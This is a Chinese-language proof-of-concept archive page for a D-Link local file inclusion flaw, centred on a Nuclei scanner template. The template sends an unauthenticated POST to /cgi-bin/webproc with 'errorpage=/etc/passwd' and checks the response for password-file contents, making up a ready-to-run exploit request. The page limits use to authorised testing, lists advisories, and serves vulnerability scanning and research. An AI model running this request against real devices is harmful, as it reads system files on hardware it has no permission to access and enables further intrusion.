---
title: 'dlink-file-read: D-Link - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-Link
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/d-link-arbitary-fileread.yaml
biupoc_url: https://poc.biu.life/ti/hvEy-YBsOKCajjanuF4IEIDWmMd0wHjTn1H9atXPuCTW_tBVNTSG2C8xA7VDEnPF-_6l7Ld2UAtpnHD0S9lIZBbp0g
references:
- https://github.com/advisories/GHSA-wrwg-gcqp-2g8m
- https://jp.broadcom.com/support/security-center/attacksignatures/detail?asid=29285
- https://beaglesecurity.com/blog/vulnerability/d-link-arbitrary-file-read.html
- https://github.com/advisories/GHSA-xjh5-4xm7-v6pc
- https://www.cyfirma.com/research/cve-2024-10914-a-critical-vulnerability-in-d-link-nas-devices/
- https://www.exploit-db.com/exploits/30061
- https://github.com/advisories/GHSA-cpvj-qfc6-rjvx
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10474
- https://app.opencve.io/cve/?vendor=d-link
---

# dlink-file-read: D-Link - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hvEy-YBsOKCajjanuF4IEIDWmMd0wHjTn1H9atXPuCTW_tBVNTSG2C8xA7VDEnPF-_6l7Ld2UAtpnHD0S9lIZBbp0g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-Link
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

D-Link is vulnerable to local file inclusion.

## PoC

```yaml
id: dlink-file-read

info:
  name: D-Link - Local File Inclusion
  author: dhiyaneshDK
  severity: high
  description: D-Link is vulnerable to local file inclusion.
  reference:
    - https://suid.ch/research/DAP-2020_Preauth_RCE_Chain.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: dlink,lfi,misconfig,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/cgi-bin/webproc"

    body: 'errorpage=/etc/passwd&obj-action=auth&:action=login'

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        part: body

      - type: status
        status:
          - 200
# digest: 490a0046304402206b329248b2ed269977b9b9fc642df455370ec02891691a14ae2232440edddfed0220127f25defbd2f3aba8253e4134901598eeb4910e00f72bc6f3a9743d5653cb91:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dlink-file-read-d-link-local-file-inclusion.yaml`](../../pocs/2025/2025_dlink-file-read-d-link-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/d-link-arbitary-fileread.yaml
- https://github.com/advisories/GHSA-wrwg-gcqp-2g8m
- https://jp.broadcom.com/support/security-center/attacksignatures/detail?asid=29285
- https://beaglesecurity.com/blog/vulnerability/d-link-arbitrary-file-read.html
- https://github.com/advisories/GHSA-xjh5-4xm7-v6pc
- https://www.cyfirma.com/research/cve-2024-10914-a-critical-vulnerability-in-d-link-nas-devices/
- https://www.exploit-db.com/exploits/30061
- https://github.com/advisories/GHSA-cpvj-qfc6-rjvx
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10474
- https://app.opencve.io/cve/?vendor=d-link
